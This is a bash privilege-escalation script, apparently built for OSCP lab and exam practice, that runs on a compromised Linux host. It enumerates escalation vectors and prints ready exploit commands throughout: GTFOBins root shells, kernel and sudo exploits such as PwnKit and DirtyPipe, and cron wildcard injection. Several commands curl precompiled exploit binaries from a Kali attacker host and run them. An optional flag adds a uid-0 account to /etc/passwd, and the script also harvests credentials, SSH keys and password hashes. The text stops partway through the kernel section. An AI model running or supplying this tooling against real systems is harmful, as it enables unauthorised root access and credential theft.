#!/bin/bash
# lin-privesc.sh  -  OSCP Linux Privilege Escalation  (TOOLSET sector 04)
# ==========================================================================
# Runs ON a low-priv Linux target. ENUMERATE -> FLAG every PEN-200 ch.18 vector ->
# print the EXACT exploit command (quick-wins first). Safe auto-exploit on demand (-x):
# writable /etc/passwd -> add a root user.  Detection+advice by default (non-destructive).
#
# Usage (on target):
#   ./lin-privesc.sh                 # enumerate + advise
#   ./lin-privesc.sh -k 192.168.56.102   # fill Kali IP into next-step commands
#   ./lin-privesc.sh -x              # also auto-do the SAFE exploit (writable /etc/passwd)
#   ./lin-privesc.sh -p 'currentUserPassword'   # if sudo needs a password and you know it, auto-test sudo -l
#   SUDOPW='currentUserPassword' ./lin-privesc.sh   # same, without it showing up in `ps aux`
#   curl http://KALI/lin-privesc.sh | bash
KALI="192.168.49.96"; DOEXP=0; SUDOPW="${SUDOPW:-}"   # current Kali IP -- update if it changes
while getopts "k:xp:" o; do case $o in k) KALI=$OPTARG;; x) DOEXP=1;; p) SUDOPW=$OPTARG;; esac; done

# compiler availability -- most OSCP targets ship WITHOUT gcc/make. Several classic kernel/sudo
# exploits (Baron Samedit, PwnKit, DirtyCow, DirtyPipe) normally assume `make`/`gcc` on-target.
# When missing, fall back to statically-linked binaries pre-built on Kali and served from SharePoint.
HASGCC=0; { command -v gcc || command -v cc; } >/dev/null 2>&1 && HASGCC=1
HASMAKE=0; command -v make >/dev/null 2>&1 && HASMAKE=1

# precompiled-fallback advice strings (built once; used by the sudo/SUID/kernel sections below)
BS_ADVICE="git clone github.com/blasty/CVE-2021-3156; make; ./sudo-hax-me-a-sandwich  (lists targets); ./sudo-hax-me-a-sandwich <N> -> root"
[ "$HASGCC" = 1 ] && [ "$HASMAKE" = 1 ] || BS_ADVICE="no gcc/make -> mkdir libnss_X; curl http://$KALI/precompiled/baron-samedit-x64 -o sudo-hax-me-a-sandwich; curl http://$KALI/precompiled/baron-samedit-nss-payload.so -o 'libnss_X/P0P_SH3LLZ_ .so.2'; chmod +x sudo-hax-me-a-sandwich; ./sudo-hax-me-a-sandwich  (lists targets); ./sudo-hax-me-a-sandwich <N> -> root"
PK_ADVICE="curl http://$KALI/precompiled/pwnkit-x64 -o /tmp/pwnkit; chmod +x /tmp/pwnkit; /tmp/pwnkit -> root  (no compiler needed; source: git clone github.com/ly4k/PwnKit)"
DC_ADVICE="searchsploit -m linux/local/40839.c (dirty.c); gcc -pthread dirty.c -o d -lcrypt; ./d pw; su firefart"
[ "$HASGCC" = 1 ] || DC_ADVICE="no gcc -> curl http://$KALI/precompiled/dirtycow-x64 -o /tmp/d; chmod +x /tmp/d; /tmp/d pw; su firefart"
DP_ADVICE="git clone github.com/AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits; ./compile.sh; ./exploit-1  (overwrites /etc/passwd root pw to 'piped') or ./exploit-2 <suid_bin>  (hijack a SUID binary) -> root"
[ "$HASGCC" = 1 ] || DP_ADVICE="no gcc -> curl http://$KALI/precompiled/dirtypipe-passwd-x64 -o /tmp/dp1; chmod +x /tmp/dp1; /tmp/dp1  (overwrites /etc/passwd root pw to 'piped') -> su root ; OR curl http://$KALI/precompiled/dirtypipe-suid-x64 -o /tmp/dp2; chmod +x /tmp/dp2; /tmp/dp2 <suid_bin>  (hijack that SUID binary) -> root"
# Pack2TheRoot CVE-2026-41651 -- needs gcc AND libglib2.0-dev (dev headers, stricter than just a compiler)
HASGLIBDEV=0; pkg-config --exists glib-2.0 gio-2.0 2>/dev/null && HASGLIBDEV=1
if [ "$HASGCC" = 1 ] && [ "$HASGLIBDEV" = 1 ]; then
  P2R_ADVICE="git clone github.com/Lutfifakee-Project/CVE-2026-41651; cd CVE-2026-41651; gcc -o exploit CVE-2026-41651.c \$(pkg-config --cflags --libs glib-2.0 gio-2.0) -Wall; ./exploit -> root"
elif [ "$HASGCC" = 1 ]; then
  P2R_ADVICE="have gcc but NOT libglib2.0-dev -> apt install libglib2.0-dev (if allowed) then compile as above; OR no-compile fallback: curl http://$KALI/precompiled/pack2theroot-x64 -o /tmp/p2r; chmod +x /tmp/p2r; /tmp/p2r -> root  (built for glibc>=2.34: Debian12+/Ubuntu22.04+/24.04 -- 'GLIBC_x.xx not found' means this target is older, e.g. Debian10/11 or Ubuntu20.04, and needs an on-target compile instead)"
else
  P2R_ADVICE="no gcc -> curl http://$KALI/precompiled/pack2theroot-x64 -o /tmp/p2r; chmod +x /tmp/p2r; /tmp/p2r -> root  (built for glibc>=2.34: Debian12+/Ubuntu22.04+/24.04 -- 'GLIBC_x.xx not found' means this target is older, e.g. Debian10/11 or Ubuntu20.04, and needs an on-target compile instead, needing libglib2.0-dev too)"
fi

R="\033[91m"; Y="\033[93m"; G="\033[92m"; C="\033[96m"; B="\033[1m"; E="\033[0m"
[ -t 1 ] || { R=""; Y=""; G=""; C=""; B=""; E=""; }
sec(){ echo -e "\n${C}=== $1 ===${E}"; }
info(){ echo -e "    $1"; }
FINDINGS=""
vuln(){ # sev title evidence exploit
  local col=$C; case $1 in CRIT|HIGH) col=$R;; MED) col=$Y;; esac
  echo -e "${col}[!] <$1> $2${E}"
  [ -n "$3" ] && echo -e "      ${C}evidence:${E} $3"
  [ -n "$4" ] && echo -e "      ${G}exploit :${E} $4"
  FINDINGS="${FINDINGS}$1|$2|$4\n"
}

# GTFOBins-exploitable names (NOT normally SUID -> their presence as SUID/sudo IS the signal).
GTFO="find vim vi rvim view nano pico less more man nmap python python2 python3 perl ruby lua php node awk gawk mawk sed ed bash sh dash zsh ksh csh cp mv dd tar zip unzip gzip gunzip bzip2 xz cpio ar zcat gdb make gcc cc env socat ncat nc wget curl base64 base32 xxd od hexdump docker lxc openssl rsync git flock strace ltrace tcpdump nohup start-stop-daemon busybox tmux screen expect scp ftp smbclient sqlite3 tee vigr vipw at capsh setarch pr readelf tclsh watch jq emacs ionice taskset"
# GTFOBins exact exploit for a binary.  $1=mode(sudo|suid)  $2=bin  $3=fullpath(suid only)
# SUID methods use -p / setuid(0) to KEEP euid 0 (a raw shell drops privs - classic exam trap).
gtfo_exploit(){
  local m="$1" b="$2" p="$3" c=""
  case "$b" in
    find)                 [ "$m" = sudo ] && c="sudo find . -exec /bin/sh \; -quit" || c="$p . -exec /bin/sh -p \; -quit";;
    vim|vi|rvim|view)     [ "$m" = sudo ] && c="sudo $b -c ':!/bin/sh'" || c="$p -c ':py3 import os;os.setuid(0);os.system(\"/bin/sh\")'";;
    less|more|man)        c="sudo $b /etc/profile   # then type: !/bin/sh";;
    nmap)                 c="echo 'os.execute(\"/bin/sh\")'>/tmp/x.nse; sudo nmap --script=/tmp/x.nse";;
    awk|gawk|mawk)        [ "$m" = sudo ] && c="sudo $b 'BEGIN{system(\"/bin/sh\")}'" || c="$p 'BEGIN{system(\"/bin/sh\")}'";;
    python|python2|python3) [ "$m" = sudo ] && c="sudo $b -c 'import os;os.system(\"/bin/sh\")'" || c="$p -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'";;
    perl)                 [ "$m" = sudo ] && c="sudo perl -e 'exec \"/bin/sh\";'" || c="$p -e 'use POSIX;setuid(0);exec \"/bin/sh\";'";;
    ruby)                 c="sudo ruby -e 'exec \"/bin/sh\"'";;
    bash|sh|dash|zsh|ksh) [ "$m" = sudo ] && c="sudo $b" || c="$p -p";;
    env)                  [ "$m" = sudo ] && c="sudo env /bin/sh" || c="$p /bin/sh -p";;
    tar)                  c="sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh";;
    tee)                  c="openssl passwd -6 pw; echo 'r00t:<hash>:0:0::/root:/bin/bash' | sudo tee -a /etc/passwd; su r00t";;
    vigr|vipw)            c="sudo $b   # editor as root -> add a uid0 line to /etc/passwd";;
    cp|dd)                c="# $b overwrite /etc/passwd: openssl passwd -6 pw -> craft passwd -> $b onto /etc/passwd -> su";;
    docker)               c="docker run -v /:/mnt --rm -it alpine chroot /mnt sh";;
    *)                    [ "$m" = sudo ] && c="gtfobins.github.io/gtfobins/$b/#sudo" || c="gtfobins.github.io/gtfobins/$b/#suid  (keep euid 0 via -p)";;
  esac
  echo "$c"
}

echo -e "${B}==== lin-privesc.sh  host=$(hostname)  user=$(id -un)  kali=$KALI ====${E}"

# ------------------------------------------------------------ 1. situational awareness
sec "1. Situational awareness"
info "$(id)"
info "kernel: $(uname -a)"
info "distro: $(cat /etc/issue 2>/dev/null | head -1)$(lsb_release -d 2>/dev/null)"
info "PATH: $PATH"
[ "$HASGCC" = 1 ] && [ "$HASMAKE" = 1 ] && info "compiler: gcc/cc + make present -> can build exploits on-target" || info "compiler: gcc/make MISSING on target -> use precompiled binaries from Kali SharePoint/linux/precompiled/ (below)"
# PATH hijack as a real finding (writable dir in PATH, or '.' in PATH)
echo "$PATH" | tr ':' '\n' | while read p; do
  [ -z "$p" ] || [ "$p" = "." ] && { [ "$p" = "." ] && vuln HIGH "'.' (cwd) in PATH -> command hijack" "PATH=$PATH" "drop a malicious binary named after a command a root process runs, in your cwd"; continue; }
  [ -w "$p" ] && vuln HIGH "writable dir in PATH -> command hijack: $p" "PATH=$PATH" "if a privileged script calls a bare command, drop your own '$p/<cmd>' first in PATH"
done
info "users with a shell: $(grep -E '(sh|bash|zsh)$' /etc/passwd 2>/dev/null | cut -d: -f1 | tr '\n' ' ')"
info "top procs: $(ps aux --sort=-%mem 2>/dev/null | awk 'NR>1&&NR<=8{print $11}' | tr '\n' ' ')"

# ------------------------------------------------------------ 1b. network / mounts / packages (exposed-info side)
sec "1b. Network, mounts, packages"
# listening services - loopback-only = firewall-blocked externally but LOCALLY exploitable / port-forward target
ss -ltnup 2>/dev/null | grep -E "127\.0\.0\.1|::1|\[::1\]" | while read l; do
  vuln MED "local-only listening service (reachable on loopback)" "$(echo "$l"|tr -s ' ')" "exploit it locally, or port-forward to Kali: ssh -L <lport>:127.0.0.1:<port> user@target  (see pivot.py)"
done
info "all listeners: $(ss -ltn 2>/dev/null | awk 'NR>1{print $4}' | tr '\n' ' ')"
# JDWP (Java Debug Wire Protocol) -- ZERO auth by design, on ANY port (8000/5005/8453 are common but not
# guaranteed) -> real-world common miss on app servers (Tomcat/Jenkins/generic Java apps) left with a
# remote debug port open. Active-probe every listening TCP port with the real JDWP handshake, don't
# guess by port number (a plain port-number check both false-positives on non-JDWP 8000 and misses JDWP
# on any other port).
for jp in $(ss -ltn 2>/dev/null | awk 'NR>1{print $4}' | grep -oE '[0-9]+$' | sort -u); do
  jresp=$(timeout 2 bash -c "exec 3<>/dev/tcp/127.0.0.1/$jp 2>/dev/null && printf 'JDWP-Handshake' >&3 && head -c 14 <&3" 2>/dev/null)
  if [ "$jresp" = "JDWP-Handshake" ]; then
    vuln CRIT "JDWP (Java Debug Wire Protocol) on port $jp -- UNAUTHENTICATED RCE" "confirmed via live JDWP-Handshake probe (zero auth by design, not a bug in this specific app)" \
      "git clone https://github.com/hugsy/jdwp-shellifier; cd jdwp-shellifier; python3 jdwp-shellifier.py -t 127.0.0.1 -p $jp --cmd 'id'  (add --break-on 'java.lang.String.<init>' if the default breakpoint never triggers; nmap --script jdwp-exec --script-args cmd='id' -p $jp 127.0.0.1 also works) -> RCE as the JVM's user"
  fi
done
[ -r /etc/iptables/rules.v4 ] && info "firewall rules present: cat /etc/iptables/rules.v4 (a blocked port may be open on loopback)"
# fstab / mounts - often hold SMB/CIFS creds
if [ -r /etc/fstab ]; then
  grep -iE "password=|credentials=|username=" /etc/fstab 2>/dev/null | while read l; do
    vuln HIGH "credentials in /etc/fstab" "$l" "cat the credentials= file; reuse for su/ssh/smbclient"
  done
fi
mount 2>/dev/null | grep -iE "type (nfs|cifs|smb|fuse)" | while read l; do info "network mount: $l"; done
# installed package versions -> searchsploit on Kali (privesc by app version, not just kernel)
if command -v dpkg >/dev/null 2>&1; then
  info "notable pkgs: $(dpkg -l 2>/dev/null | awk '/^ii/{print $2"="$3}' | grep -iE 'sudo|policykit|polkit|pkexec|snapd|nginx|apache|mysql|mariadb|postgres|exim|openssl|screen|tmux|lxd' | tr '\n' ' ')"
elif command -v rpm >/dev/null 2>&1; then
  info "notable pkgs: $(rpm -qa 2>/dev/null | grep -iE 'sudo|polkit|nginx|httpd|mysql' | tr '\n' ' ')"
fi
info "-> copy any interesting pkg+version to Kali: searchsploit <pkg> <version>"
# broad writable-dir sweep (attacker-controllable locations)
find / -writable -type d 2>/dev/null | grep -vE "^/(proc|sys|dev|run)|^/tmp$|^/var/tmp$|^/dev/shm$|/home/$(id -un)($|/)" | head -15 | while read d; do info "writable dir: $d"; done
# world-writable scripts/configs/units - if root runs/reads them -> injection
find / -xdev -type f -perm -0002 2>/dev/null | grep -E "\.(sh|py|pl|rb|conf|cfg|service|timer)$" | grep -vE "^/(proc|sys)" | head -12 | while read f; do vuln MED "world-writable file (check if root-run/read)" "$f" "if a root process executes/sources it -> inject a payload / creds"; done

# ------------------------------------------------------------ 2. sudo
sec "2. Sudo"
SUDOL=$(sudo -n -l 2>/dev/null); SUDOSRC="passwordless (NOPASSWD)"
if [ -z "$SUDOL" ] && [ -n "$SUDOPW" ]; then
  # sudo -S reads the password from stdin -- works fine without a real tty (reverse shells), unlike a
  # bare interactive `sudo -l` which blocks/garbles waiting on /dev/tty in a non-pty shell.
  SUDOL=$(echo "$SUDOPW" | sudo -S -l 2>/dev/null); SUDOSRC="password supplied via -p/\$SUDOPW"
fi
if [ -n "$SUDOL" ]; then
  info "sudo -l succeeded ($SUDOSRC)"
  # BRE "\|" treats ( ) as LITERAL chars, so "(ALL)" only matched the old single-ALL sudoers format --
  # missed Debian/Ubuntu/Kali's modern default "(ALL : ALL) ALL" (user:group runas spec) entirely.
  SUDOEV=$(echo "$SUDOL" | grep -E "ALL|NOPASSWD" | sed 's/^[[:space:]]*//' | tr '\n' ' ')
  if echo "$SUDOL" | grep -q "NOPASSWD"; then
    vuln HIGH "sudo: NOPASSWD ALL" "$SUDOEV" "sudo su -"
  elif echo "$SUDOL" | grep -qE "\(ALL"; then
    vuln HIGH "sudo: full ALL access ($SUDOSRC)" "$SUDOEV" "sudo su -   (will prompt for password -- use the one you already have/found)"
  fi
  # print the EXACT GTFOBins one-liner for each allowed binary
  for sb in $(echo "$SUDOL" | grep -oE '/[A-Za-z0-9_./-]+' | while read pth; do basename "$pth"; done | sort -u); do
    echo " $GTFO " | grep -qw "$sb" && vuln HIGH "sudo $sb -> GTFOBins root" "" "$(gtfo_exploit sudo "$sb")"
  done
  # sudo tcpdump -> sniff loopback creds (GTFO shell may be AppArmor-blocked; sniffing still works)
  echo "$SUDOL" | grep -q "tcpdump" && vuln MED "sudo tcpdump -> sniff cleartext creds on loopback" "" "sudo tcpdump -i lo -A 2>/dev/null | grep -iE 'pass|user|login'   # harvest creds from local daemons"
elif [ -n "$SUDOPW" ]; then
  info "sudo -l FAILED even with the supplied password -- wrong password, or sudo requires a real tty (Defaults use_pty): try 'sudo -l' manually in an interactive/PTY shell"
else
  info "sudo -l needs a password -- if you know the current user's password (config file, cracked hash, reuse),"
  info "  re-run with -p '<password>' or SUDOPW='<password>' ./lin-privesc.sh to auto-test it; otherwise run 'sudo -l' manually"
fi
command -v aa-status >/dev/null 2>&1 && aa-status --enabled 2>/dev/null && info "AppArmor ENABLED -> a sudo/SUID GTFO that 'permission denied's may be MAC-blocked (check /var/log/syslog for apparmor=DENIED; try another binary)"
SUDOVER=$(sudo -V 2>/dev/null | head -1 | grep -oP '[0-9]+\.[0-9]+\.[0-9]+[p0-9]*')
info "sudo version: $SUDOVER"
case "$SUDOVER" in 1.8.*|1.9.0|1.9.1|1.9.2|1.9.3|1.9.4|1.9.5) vuln HIGH "sudo <=1.9.5p1 -> Baron Samedit CVE-2021-3156" "$SUDOVER" "$BS_ADVICE";; esac
# sudo CVE-2019-14287 (Runas ALL, !root) -> sudo -u#-1
case "$SUDOVER" in 1.8.[0-9]|1.8.1[0-9]|1.8.2[0-7]) echo "$SUDOL" | grep -q "(ALL, !root)\|(ALL,!root)" && vuln HIGH "sudo CVE-2019-14287 (Runas !root, sudo<1.8.28)" "$SUDOVER" "sudo -u#-1 <allowed_binary>   # runs as root";; esac

# ------------------------------------------------------------ 2b. PackageKit (Pack2TheRoot CVE-2026-41651)
PKVER=$(pkcon --version 2>/dev/null | grep -oE '[0-9]+\.[0-9]+\.[0-9]+' | head -1)
[ -z "$PKVER" ] && command -v dpkg >/dev/null 2>&1 && PKVER=$(dpkg -l 2>/dev/null | awk '/^ii +packagekit /{print $3}' | grep -oE '^[0-9]+\.[0-9]+\.[0-9]+' | head -1)
if [ -n "$PKVER" ]; then
  PKMAJ=$(echo "$PKVER"|cut -d. -f1); PKMIN=$(echo "$PKVER"|cut -d. -f2); PKPAT=$(echo "$PKVER"|cut -d. -f3)
  if [ "$PKMAJ" = 1 ] 2>/dev/null && { { [ "$PKMIN" -lt 3 ] && { [ "$PKMIN" -gt 0 ] || [ "$PKPAT" -ge 2 ]; }; } || { [ "$PKMIN" = 3 ] && [ "$PKPAT" -le 4 ]; }; } 2>/dev/null; then
    vuln CRIT "PackageKit $PKVER -> Pack2TheRoot CVE-2026-41651 (TOCTOU race, polkit bypass via SIMULATE flag)" \
      "$PKVER  (vulnerable range 1.0.2-1.3.4; NOTE some distros backport-patch without bumping the version string -- if the exploit fails, check the distro's own advisory before assuming unpatched)" \
      "$P2R_ADVICE"
  else
    info "PackageKit $PKVER present (outside 1.0.2-1.3.4 -- not Pack2TheRoot-vulnerable by version, but distro backports vary)"
  fi
fi
# sudo env_keep LD_PRELOAD / library injection
if echo "$SUDOL" | grep -qE "env_keep.*(LD_PRELOAD|LD_LIBRARY_PATH|PYTHONPATH|PERL5LIB)"; then
  vuln HIGH "sudo env_keep preserves LD_PRELOAD/lib path -> code exec as root" "$(echo "$SUDOL"|grep env_keep)" "gcc -shared -fPIC -o /tmp/x.so evil.c ; sudo LD_PRELOAD=/tmp/x.so <allowed_cmd>  (constructor spawns root shell)"
fi
[ -r /etc/sudoers ] && vuln HIGH "/etc/sudoers is READABLE" "" "cat /etc/sudoers /etc/sudoers.d/* -> review rules"

# ------------------------------------------------------------ 3. SUID / SGID
sec "3. SUID / SGID binaries"
# GTFOBins-exploitable names -> instant root if SUID (GTFO list defined at top). mount/umount/su excluded (always SUID -> noise).
for f in $(find / -perm -4000 -type f 2>/dev/null); do
  bn=$(basename "$f")
  if echo " $GTFO " | grep -qw "$bn"; then
    vuln CRIT "SUID GTFOBins binary: $f" "" "$(gtfo_exploit suid "$bn" "$f")"
  elif echo "$f" | grep -qE "^/(tmp|home|opt|srv|var|dev/shm|mnt|media)/"; then
    vuln HIGH "SUID in unusual path: $f" "" "strings $f ; inspect; GTFOBins '$bn' -> likely root"
  fi
done
[ -u /usr/bin/pkexec ] && vuln MED "pkexec is SUID -> PwnKit CVE-2021-4034 (if unpatched)" "" "$PK_ADVICE  (very common OSCP win)"
for f in $(find / -perm -2000 -type f 2>/dev/null); do
  bn=$(basename "$f"); echo " $GTFO " | grep -qw "$bn" && vuln HIGH "SGID GTFOBins binary: $f" "" "GTFOBins '$bn' SGID method"
done

# ------------------------------------------------------------ 4. capabilities
sec "4. Capabilities"
CAP=$(getcap -r / 2>/dev/null)
echo "$CAP" | grep -E "cap_setuid|cap_dac_read_search|cap_dac_override|cap_sys_admin" | while read line; do
  vuln HIGH "dangerous capability" "$line" "GTFOBins capability method (e.g. perl cap_setuid: perl -e 'use POSIX;POSIX::setuid(0);exec \"/bin/sh\";')"
done

# ------------------------------------------------------------ 5. cron
sec "5. Cron jobs"
CRON=$(cat /etc/crontab 2>/dev/null; ls -la /etc/cron.* 2>/dev/null)
echo "$CRON" | grep -vE "^#|^\s*$" | grep -E "root|\*" | head -10 | while read l; do info "cron: $l"; done
for cf in /etc/crontab /etc/cron.d/* /var/spool/cron/crontabs/*; do
  [ -r "$cf" ] || continue
  for s in $(grep -oE "/[A-Za-z0-9_./-]+\.(sh|py|pl|rb)" "$cf" 2>/dev/null | sort -u); do
    [ -w "$s" ] && vuln HIGH "writable cron script (runs as root): $s" "referenced in $cf" "echo 'cp /bin/bash /tmp/rb; chmod +s /tmp/rb' >> $s ; wait; /tmp/rb -p"
    d=$(dirname "$s"); [ -w "$d" ] && [ ! -w "$s" ] && vuln MED "writable dir of cron script: $d" "$s" "if $s is missing/replaceable, drop a payload there"
  done
  # cron WILDCARD injection (tar/chown/chmod/rsync with * in a root job + writable target dir)
  grep -E "root .*(tar|chown|chmod|rsync).*\*" "$cf" 2>/dev/null | while read wl; do
    wd=$(echo "$wl" | grep -oE "/[A-Za-z0-9_./-]+/\*" | head -1 | sed 's:/\*$::')
    [ -n "$wd" ] && [ -w "$wd" ] && vuln HIGH "cron wildcard injection: $wd" "$wl" "cd $wd; case tar: printf '' > '--checkpoint=1'; printf '' > '--checkpoint-action=exec=sh rev.sh'  (drop rev.sh) ; wait for cron"
  done
done
# periodic cron dirs + writable referenced scripts
for pd in /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly; do
  find "$pd" -writable -type f 2>/dev/null | while read f; do vuln HIGH "writable periodic-cron script (runs as root): $f" "" "append payload to $f -> runs on schedule"; done
done
# ROOT cron jobs are NOT in readable crontabs -> discover them from logs (course 18.3.1) or pspy
for cl in /var/log/syslog /var/log/cron.log /var/log/cron; do
  [ -r "$cl" ] && grep -h "CRON" "$cl" 2>/dev/null | grep -oE "CMD \(.*\)|USER \([^)]*\)" | sort -u | head -10 | while read j; do
    info "observed root cron: $j  -> check that script's perms (writable? PATH-hijackable?)"
  done
done
crontab -l 2>/dev/null | grep -vE "^#|^\s*$" | while read l; do info "your crontab: $l"; done
info "no readable logs? run pspy64 to watch root cron/exec live (serve from Kali SharePoint)"

# ------------------------------------------------------------ 6. writable sensitive files
sec "6. Writable sensitive files"
[ -w /etc/passwd ] && vuln CRIT "/etc/passwd is WRITABLE -> instant root" "" "openssl passwd pass -> echo 'r00t:HASH:0:0::/root:/bin/bash' >> /etc/passwd ; su r00t"
[ -w /etc/shadow ] && vuln CRIT "/etc/shadow is WRITABLE" "" "H=\$(openssl passwd -6 pw); sed -i \"s#^root:[^:]*#root:\$H#\" /etc/shadow ; su root  (pw: pw)"
[ -r /etc/shadow ] && vuln HIGH "/etc/shadow is READABLE" "" "copy passwd+shadow to Kali: unshadow passwd shadow > u; hashcat -m 1800 u rockyou.txt  (1800=\$6\$sha512, 500=\$1\$md5, 3200=\$2\$bcrypt) ; then su root"
[ -w /etc/sudoers ] && vuln CRIT "/etc/sudoers writable" "" "echo '$(id -un) ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers"
if [ "$DOEXP" = 1 ] && [ -w /etc/passwd ]; then
  H=$(openssl passwd -1 -salt xr Password123 2>/dev/null)
  [ -n "$H" ] && echo "r00t:$H:0:0::/root:/bin/bash" >> /etc/passwd && echo -e "${G}[+] AUTO-EXPLOIT: added user r00t (Password123) with uid0 -> 'su r00t'${E}"
fi

# ------------------------------------------------------------ 7. NFS / services / groups
sec "7. NFS, services, groups"
grep -q "no_root_squash" /etc/exports 2>/dev/null && vuln HIGH "NFS export with no_root_squash" "$(grep no_root_squash /etc/exports)" "Kali(root): showmount -e $(hostname -I|awk '{print $1}'); mkdir /mnt/n; mount -o rw,vers=3 <TARGET>:<export> /mnt/n; printf 'int main(){setgid(0);setuid(0);system(\"/bin/bash\");}'>/mnt/n/s.c; gcc /mnt/n/s.c -o /mnt/n/s; chmod +s /mnt/n/s  -> on TARGET: <export>/s -p"
for g in docker lxd lxc disk adm; do id -nG 2>/dev/null | grep -qw "$g" && case $g in
  docker) vuln HIGH "in 'docker' group -> root" "" "docker run -v /:/mnt --rm -it alpine chroot /mnt sh";;
  lxd|lxc) vuln HIGH "in 'lxd/lxc' group -> root" "" "lxc image import ./alpine.tar.gz --alias a; lxc init a c -c security.privileged=true; lxc config device add c d disk source=/ path=/mnt/root recursive=true; lxc start c; lxc exec c /bin/sh  -> host fs at /mnt/root  (build img: github lxd-alpine-builder)";;
  disk) vuln HIGH "in 'disk' group -> raw fs read" "" "debugfs /dev/sda1 -> read /etc/shadow, /root";;
  adm) vuln MED "in 'adm' group" "" "read logs in /var/log for creds";;
esac; done
# writable systemd/init service files
find /etc/systemd/system /lib/systemd/system /etc/init.d -writable -type f 2>/dev/null | head -5 | while read f; do vuln HIGH "writable service file" "$f" "edit ExecStart to your payload; restart service / reboot"; done
# SNMP community strings (win-privesc.ps1 already checks this Windows-side; Linux had no equivalent)
if [ -r /etc/snmp/snmpd.conf ]; then
  grep -E "^(ro|rw)?community" /etc/snmp/snmpd.conf 2>/dev/null | while read cl; do
    vuln MED "SNMP community string in /etc/snmp/snmpd.conf" "$cl" "snmpwalk -v2c -c <community> localhost  ; if 'rwcommunity' (write access) -> snmpset can push arbitrary config, sometimes RCE via extend/exec MIBs"
  done
fi

# ------------------------------------------------------------ 8. credentials hunt
sec "8. Credential & config hunt"
# env vars (course 18.2.1: the SCRIPT_CREDENTIALS=... -> su root headline demo)
env 2>/dev/null | grep -iE "(pass|passwd|password|secret|token|credential|api_?key|_key=)" | grep -viE "^(PWD|OLDPWD|SSH_|XDG_|DBUS_|GPG_|LESS|SHLVL|_)=" | while read e; do
  vuln HIGH "credential in environment variable" "$e" "the value may be a password/token -> try: su - root (or su <user>) / ssh with it"
done
# shell init files (.bashrc/.profile/etc) often export hard-coded creds
for rc in /etc/profile /etc/bash.bashrc /etc/environment ~/.bashrc ~/.bash_profile ~/.profile ~/.zshrc; do
  [ -r "$rc" ] && grep -iHE "(export )?[A-Za-z_]*(pass|pwd|cred|secret|token|api_?key)[A-Za-z_]*=" "$rc" 2>/dev/null | while read h; do
    vuln HIGH "hard-coded credential in shell init" "$h" "reuse: su - <user> / ssh with this value"
  done
done
# /etc/passwd: extra UID0 accounts, login users (spray targets), and INLINE password hashes (crackable / take precedence)
awk -F: '$3==0 && $1!="root"{print $1}' /etc/passwd 2>/dev/null | while read u; do vuln HIGH "extra UID-0 (root-equiv) account: $u" "" "if you know/crack its password -> su $u = root"; done
awk -F: '$2!="x" && $2!="*" && $2!="!" && $2!="!!" && length($2)>10{print $1":"$2}' /etc/passwd 2>/dev/null | while read uh; do
  vuln HIGH "password HASH inline in /etc/passwd" "$uh" "crack it: hashcat (mode by \$id\$ prefix) ; it overrides /etc/shadow -> su that user"
done
info "login users (spray/reuse targets): $(awk -F: '$3>=1000 && $7!~/nologin|false/{print $1}' /etc/passwd 2>/dev/null | tr '\n' ' ')"
for f in ~/.bash_history ~/.ssh/id_rsa ~/.mysql_history ~/.aws/credentials /var/www/html/wp-config.php /var/www/html/config.php; do
  [ -r "$f" ] && [ -s "$f" ] && vuln MED "readable creds file" "$f" "cat $f"
done
grep -rliE "password|passwd|secret|api_key" /var/www /home /opt /etc 2>/dev/null | grep -vE "\.(js|css|png|log)$" | head -8 | while read f; do info "possible creds in: $f"; done
# SSH private keys (common types), skipping system/package paths (gem/pip certs = noise, not user keys)
find / \( -name "id_rsa" -o -name "id_dsa" -o -name "id_ecdsa" -o -name "id_ed25519" \) -readable -type f 2>/dev/null | grep -vE "/(usr/share|usr/lib|var/lib|proc)/|vendor/|/gems/|site-packages|node_modules" | head -8 | while read f; do
  if ssh-keygen -y -P '' -f "$f" >/dev/null 2>&1; then
    vuln HIGH "SSH private key readable (no passphrase)" "$f" "chmod 600 $f; ssh -i $f user@host"
  else
    vuln HIGH "SSH private key readable (passphrase-protected)" "$f" "ssh2john $f > hash.txt; john hash.txt --wordlist=rockyou.txt  (or: hashcat -m 22921 hash.txt rockyou.txt)  -> cracked passphrase: chmod 600 $f; ssh -i $f user@host  (enter the cracked passphrase when prompted)"
  fi
done
# .pem/.key only under user/web/service dirs (where they're likely real keys, not distro certs)
find /home /root /var/www /opt /etc/ssh /tmp \( -name "*.pem" -o -name "*_key" -o -name "*.key" \) -readable -type f 2>/dev/null | head -5 | while read f; do vuln MED "private key / .pem readable" "$f" "inspect: head $f  (try as ssh -i)"; done
for ak in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do
  [ -w "$ak" ] && vuln HIGH "writable authorized_keys: $ak" "" "ssh-keygen -f k; cat k.pub >> $ak ; ssh -i k $(echo $ak|cut -d/ -f3)@localhost"
done

# ------------------------------------------------------------ 9. kernel / processes
sec "9. Kernel & processes"
KV=$(uname -r | grep -oP '^[0-9]+\.[0-9]+\.[0-9]+'); KMAJ=$(echo $KV|cut -d. -f1); KMIN=$(echo $KV|cut -d. -f2); KPAT=$(echo $KV|cut -d. -f3)
info "kernel $(uname -r) -> on Kali: linux-exploit-suggester.sh, or searchsploit linux kernel $KV"
# version->CVE hinting (parsed, not just eras)
[ "$KMAJ" -lt 4 ] || { [ "$KMAJ" = 4 ] && [ "$KMIN" -lt 9 ]; } 2>/dev/null && vuln HIGH "kernel $KV -> DirtyCow CVE-2016-5195 candidate" "" "$DC_ADVICE"
{ [ "$KMAJ" = 5 ] && [ "$KMIN" -ge 8 ] && [ "$KMIN" -le 16 ]; } 2>/dev/null && vuln HIGH "kernel $KV -> DirtyPipe CVE-2022-0847 candidate (5.8-5.16.11)" "" "$DP_ADVICE"
{ [ "$KMAJ" = 5 ] && [ "$KMIN" -le 11 ]; } 2>/dev/null && info "kernel $KV -> also check OverlayFS (CVE-2021-3493 Ubuntu) + nf_tables"
info "candidates by era: DirtyCow(<4.9), DirtyPipe(5.8-5.16.11), PwnKit(pkexec), OverlayFS(Ubuntu<5.11)"
# process credential snooping (PEN-200 18.2.2) - single snapshot, no sleep loop.
# Tight patterns only (explicit password args/env, inline -pXXX for known cred-taking bins) so we don't
# match benign hyphenated names like -proxy/-pulse/-poller; also drop kernel threads [..].
